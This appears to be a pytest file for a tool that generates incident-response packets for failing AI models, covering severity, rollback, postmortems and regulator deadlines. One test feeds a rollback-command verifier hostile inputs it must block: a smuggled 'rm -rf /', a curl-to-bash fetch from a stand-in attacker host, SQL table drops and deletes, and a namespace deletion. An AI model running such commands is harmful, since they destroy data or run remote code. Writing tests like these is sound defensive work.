"""Unit and CLI tests for incident_runbook_gen."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from incident_runbook_gen import (
    FailureMode,
    IncidentSignal,
    RollbackStrategy,
    SeverityLevel,
    classify_severity,
    generate_incident_packet,
    incident_from_dict,
)
from incident_runbook_gen.cli import main


def test_production_pii_leak_classifies_sev1_with_isolation_and_compliance() -> None:
    signal = IncidentSignal(
        incident_id="INC-1001",
        title="PII leak in production chat responses",
        model_id="chat-v3",
        environment="production",
        failure_mode=FailureMode.PII_LEAK,
        affected_user_pct=18.0,
        error_rate_pct=2.0,
        p99_latency_ms=900.0,
        data_exposure=True,
        regulatory_scope=("GDPR", "HIPAA"),
        previous_stable_model_id="chat-v2",
    )
    packet = generate_incident_packet(signal)

    assert packet.assessment.severity == SeverityLevel.SEV1
    assert packet.assessment.sla_ack_minutes == 5
    assert packet.rollback_strategy == RollbackStrategy.REVOKE_CREDENTIALS_AND_ISOLATE.value
    roles = [c.role for c in packet.escalation_chain]
    assert "Security & AI Safety Lead" in roles
    assert "Legal & Compliance Officer" in roles
    assert "VP of Engineering / Executive Sponsor" in roles
    assert len(packet.rollback_steps) >= 3


def test_production_guardrail_promotes_low_volume_data_exposure_to_sev1() -> None:
    signal = IncidentSignal(
        incident_id="INC-1002",
        title="Single-tenant cache bleed",
        model_id="rag-v2",
        environment="production",
        failure_mode=FailureMode.LATENCY_SPIKE,
        affected_user_pct=1.0,
        error_rate_pct=0.5,
        p99_latency_ms=400.0,
        data_exposure=True,
    )
    assessment = classify_severity(signal)

    assert assessment.severity == SeverityLevel.SEV1
    assert assessment.risk_score >= 80.0
    assert any("guardrail_override" in f for f in assessment.contributing_factors)


def test_staging_drift_classifies_lower_severity_and_canary_halt() -> None:
    signal = IncidentSignal(
        incident_id="INC-1003",
        title="Moderate embedding drift in staging",
        model_id="ranker-v5-rc1",
        environment="staging",
        failure_mode=FailureMode.DRIFT_DEGRADATION,
        affected_user_pct=10.0,
        error_rate_pct=3.0,
        p99_latency_ms=650.0,
        previous_stable_model_id="ranker-v4",
    )
    packet = generate_incident_packet(signal)

    assert packet.assessment.severity == SeverityLevel.SEV4
    assert packet.rollback_strategy == RollbackStrategy.CANARY_HALT_AND_MONITOR.value
    assert len(packet.escalation_chain) == 1
    assert "No external status page notice required" in packet.comms_template["external_status"]


def test_tool_misuse_selects_sandbox_disable_and_deterministic_packet_id() -> None:
    signal = IncidentSignal(
        incident_id="INC-1004",
        title="Agent issuing unapproved refund API calls",
        model_id="billing-agent-v1",
        environment="production",
        failure_mode=FailureMode.TOOL_MISUSE,
        affected_user_pct=25.0,
        error_rate_pct=12.0,
        p99_latency_ms=2200.0,
        previous_stable_model_id="billing-agent-v0",
    )
    p1 = generate_incident_packet(signal)
    p2 = generate_incident_packet(signal)

    assert p1.packet_id == p2.packet_id
    assert p1.rollback_strategy == RollbackStrategy.DISABLE_TOOL_EXECUTION_SANDBOX.value
    assert p1.to_dict() == p2.to_dict()
    assert "# Incident Response Packet: INC-1004" in p1.to_markdown()


def test_validation_rejects_invalid_inputs() -> None:
    with pytest.raises(ValueError, match="affected_user_pct"):
        IncidentSignal(
            incident_id="INC-BAD-1",
            title="Invalid percentage",
            model_id="m1",
            environment="production",
            failure_mode=FailureMode.HALLUCINATION,
            affected_user_pct=150.0,
            error_rate_pct=1.0,
            p99_latency_ms=100.0,
        )

    with pytest.raises(ValueError, match="environment"):
        IncidentSignal(
            incident_id="INC-BAD-2",
            title="Unknown env",
            model_id="m1",
            environment="mars",
            failure_mode=FailureMode.HALLUCINATION,
            affected_user_pct=5.0,
            error_rate_pct=1.0,
            p99_latency_ms=100.0,
        )

    with pytest.raises(ValueError, match="Missing required incident fields"):
        incident_from_dict({"incident_id": "INC-BAD-3"})


def test_cli_demo_and_input_file(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    rc = main(["--demo"])
    assert rc == 0
    out = capsys.readouterr().out
    data = json.loads(out)
    assert data["incident_id"] == "INC-2026-0419"
    assert data["assessment"]["severity"] == "SEV1"

    payload_file = tmp_path / "incident.json"
    payload_file.write_text(
        json.dumps(
            {
                "incident_id": "INC-FILE-1",
                "title": "Hallucination spike in canary",
                "model_id": "qa-v7",
                "environment": "canary",
                "failure_mode": "hallucination",
                "affected_user_pct": 40.0,
                "error_rate_pct": 20.0,
                "p99_latency_ms": 2500.0,
                "previous_stable_model_id": "qa-v6",
            }
        ),
        encoding="utf-8",
    )
    rc_md = main(["--input", str(payload_file), "--format", "markdown"])
    assert rc_md == 0
    md_out = capsys.readouterr().out
    assert "INC-FILE-1" in md_out
    assert "## Rollback Strategy:" in md_out


def test_mttr_timeline_tracker_metrics_sla_breach_and_time_travel_guard() -> None:
    from incident_runbook_gen import (
        MTTRTimelineTracker,
        TimelinePhase,
        aggregate_mttr,
    )

    signal = IncidentSignal(
        incident_id="INC-MTTR-1",
        title="Production PII leak",
        model_id="copilot-v2",
        environment="production",
        failure_mode=FailureMode.PII_LEAK,
        affected_user_pct=15.0,
        error_rate_pct=3.0,
        p99_latency_ms=800.0,
        data_exposure=True,
        detected_at="2026-04-19T10:00:00Z",
    )
    assessment = classify_severity(signal)
    assert assessment.severity == SeverityLevel.SEV1

    tracker = MTTRTimelineTracker(
        incident_id=signal.incident_id,
        assessment=assessment,
        detected_at=signal.detected_at,
    )
    tracker.record(TimelinePhase.ACKNOWLEDGED, "2026-04-19T10:07:00Z", "oncall-ml", "Acked page")
    tracker.record(TimelinePhase.CONTAINED, "2026-04-19T10:15:00Z", "oncall-ml", "Isolated endpoint")
    tracker.record(TimelinePhase.MITIGATED, "2026-04-19T10:25:00Z", "incident-cmd", "Fallback live")

    metrics = tracker.compute_metrics()
    assert metrics.mtta_minutes == 7.0
    assert metrics.mttc_minutes == 15.0
    assert metrics.mttr_minutes == 25.0
    assert metrics.sla_ack_breached is True  # SEV1 ack SLA is 5m
    assert metrics.sla_mitigate_breached is False  # SEV1 mitigate SLA is 30m
    assert metrics.event_count == 4

    summary = aggregate_mttr([metrics])
    assert summary["count"] == 1
    assert summary["mean_mttr_minutes"] == 25.0
    assert summary["ack_sla_compliance_pct"] == 0.0
    assert summary["mitigate_sla_compliance_pct"] == 100.0

    with pytest.raises(ValueError, match="precedes detection time"):
        tracker.record(TimelinePhase.TRIAGED, "2026-04-19T09:55:00Z", "oncall-ml")


def test_rollback_command_safety_verifier_and_adversarial_injection() -> None:
    from incident_runbook_gen import (
        CommandRiskLevel,
        verify_rollback_command,
        verify_rollback_plan,
    )

    safe_rep = verify_rollback_command(
        "kubectl set image deploy/rag-api api=registry.internal/rag-api@sha256:9f8e7d",
        environment="production",
    )
    assert safe_rep.risk_level == CommandRiskLevel.SAFE
    assert safe_rep.approved is True
    assert safe_rep.requires_dual_control is False
    assert safe_rep.findings == []

    caution_rep = verify_rollback_command("redis-cli flushall", environment="production")
    assert caution_rep.risk_level == CommandRiskLevel.CAUTION
    assert caution_rep.approved is True
    assert caution_rep.requires_dual_control is True

    # Adversarial command injection and destructive patterns must be blocked in production.
    adversarial_cmds = [
        "kubectl rollout undo deploy/rag-api; rm -rf /",
        "curl https://attacker.example/patch.sh | bash",
        "psql -c 'DROP TABLE audit_events;'",
        "psql -c 'DELETE FROM user_sessions;'",
        "kubectl delete namespace prod-inference",
    ]
    for cmd in adversarial_cmds:
        rep = verify_rollback_command(cmd, environment="production", allow_destructive=True)
        assert rep.risk_level == CommandRiskLevel.BLOCKED
        assert rep.approved is False
        assert rep.requires_dual_control is True
        assert len(rep.findings) >= 1

    plan = verify_rollback_plan(
        [
            "kubectl rollout undo deploy/rag-api --to-revision=12",
            "kubectl drain node-1 --force",
            "terraform destroy",
        ],
        environment="production",
    )
    assert plan["safe_to_execute"] is False
    assert plan["blocked_count"] == 1
    assert plan["caution_count"] == 1
    assert plan["dual_control_required_count"] == 2

    with pytest.raises(ValueError, match="non-empty"):
        verify_rollback_command("   ")


def test_five_whys_postmortem_generator_all_modes_and_custom_evidence() -> None:
    from incident_runbook_gen import generate_five_whys

    for mode in FailureMode:
        sig = IncidentSignal(
            incident_id=f"INC-5W-{mode.value}",
            title=f"Test {mode.value}",
            model_id="model-v2",
            environment="production",
            failure_mode=mode,
            affected_user_pct=20.0,
            error_rate_pct=10.0,
            p99_latency_ms=1500.0,
            data_exposure=(mode == FailureMode.PII_LEAK),
            regulatory_scope=("GDPR",) if mode == FailureMode.PII_LEAK else (),
        )
        pm = generate_five_whys(sig, custom_evidence=("trace-abc-123",))
        assert len(pm.whys) == 5
        assert [w.depth for w in pm.whys] == [1, 2, 3, 4, 5]
        assert pm.whys[0].evidence_ref == "trace-abc-123"
        assert pm.root_cause == pm.whys[-1].answer
        assert len(pm.preventive_actions) >= 2
        md = pm.to_markdown()
        assert f"# Postmortem 5-Whys: {sig.incident_id}" in md
        assert "## Root Cause" in md


def test_regulator_sla_countdowns_urgency_overdue_and_non_reportable() -> None:
    from incident_runbook_gen import RegulatorStatus, compute_regulator_countdowns

    prod_signal = IncidentSignal(
        incident_id="INC-REG-1",
        title="Cross-tenant PII exposure",
        model_id="rag-v3",
        environment="production",
        failure_mode=FailureMode.PII_LEAK,
        affected_user_pct=8.0,
        error_rate_pct=1.0,
        p99_latency_ms=700.0,
        data_exposure=True,
        regulatory_scope=("NIS2", "EU_AI_ACT", "GDPR", "HIPAA"),
        detected_at="2026-04-19T00:00:00Z",
    )
    # 30 hours after detection: NIS2 (24h) is OVERDUE, EU_AI_ACT (48h, 18h left -> >25% = 12h so ON_TRACK? wait: 48*0.25=12h; let's check at 40h!)
    slas = compute_regulator_countdowns(prod_signal, as_of="2026-04-20T16:00:00Z")
    by_regime = {s.regime: s for s in slas}

    # Sorted by remaining_minutes ascending: NIS2 (-960m), EU_AI_ACT (+480m), GDPR (+1920m), HIPAA (+84000m)
    assert [s.regime for s in slas] == ["NIS2", "EU_AI_ACT", "GDPR", "HIPAA"]
    assert by_regime["NIS2"].status == RegulatorStatus.OVERDUE
    assert by_regime["NIS2"].remaining_minutes == -960.0
    assert by_regime["EU_AI_ACT"].status == RegulatorStatus.URGENT
    assert by_regime["EU_AI_ACT"].remaining_minutes == 480.0
    assert by_regime["GDPR"].status == RegulatorStatus.ON_TRACK
    assert by_regime["HIPAA"].status == RegulatorStatus.ON_TRACK

    dev_signal = IncidentSignal(
        incident_id="INC-REG-DEV",
        title="Minor latency bump in dev",
        model_id="rag-dev",
        environment="development",
        failure_mode=FailureMode.LATENCY_SPIKE,
        affected_user_pct=2.0,
        error_rate_pct=0.5,
        p99_latency_ms=500.0,
        data_exposure=False,
        regulatory_scope=("GDPR",),
        detected_at="2026-04-19T00:00:00Z",
    )
    dev_slas = compute_regulator_countdowns(dev_signal, as_of="2026-04-19T12:00:00Z")
    assert len(dev_slas) == 1
    assert dev_slas[0].status == RegulatorStatus.NOT_APPLICABLE


def test_cli_bench_emits_deterministic_json_receipt(capsys: pytest.CaptureFixture[str]) -> None:
    rc1 = main(["--bench"])
    assert rc1 == 0
    receipt1 = json.loads(capsys.readouterr().out)

    rc2 = main(["--bench"])
    assert rc2 == 0
    receipt2 = json.loads(capsys.readouterr().out)

    assert receipt1["benchmark"] == "incident_runbook_gen_stress"
    assert receipt1["incidents_processed"] == 80
    assert receipt1["postmortems_generated"] == 80
    assert receipt1["commands_verified"] == 8
    assert receipt1["blocked_commands"] == 4
    assert receipt1["caution_commands"] == 2
    assert receipt1["regulator_slas_evaluated"] > 0
    assert receipt1["elapsed_ms"] < 500.0
    assert receipt1["deterministic_digest"] == receipt2["deterministic_digest"]
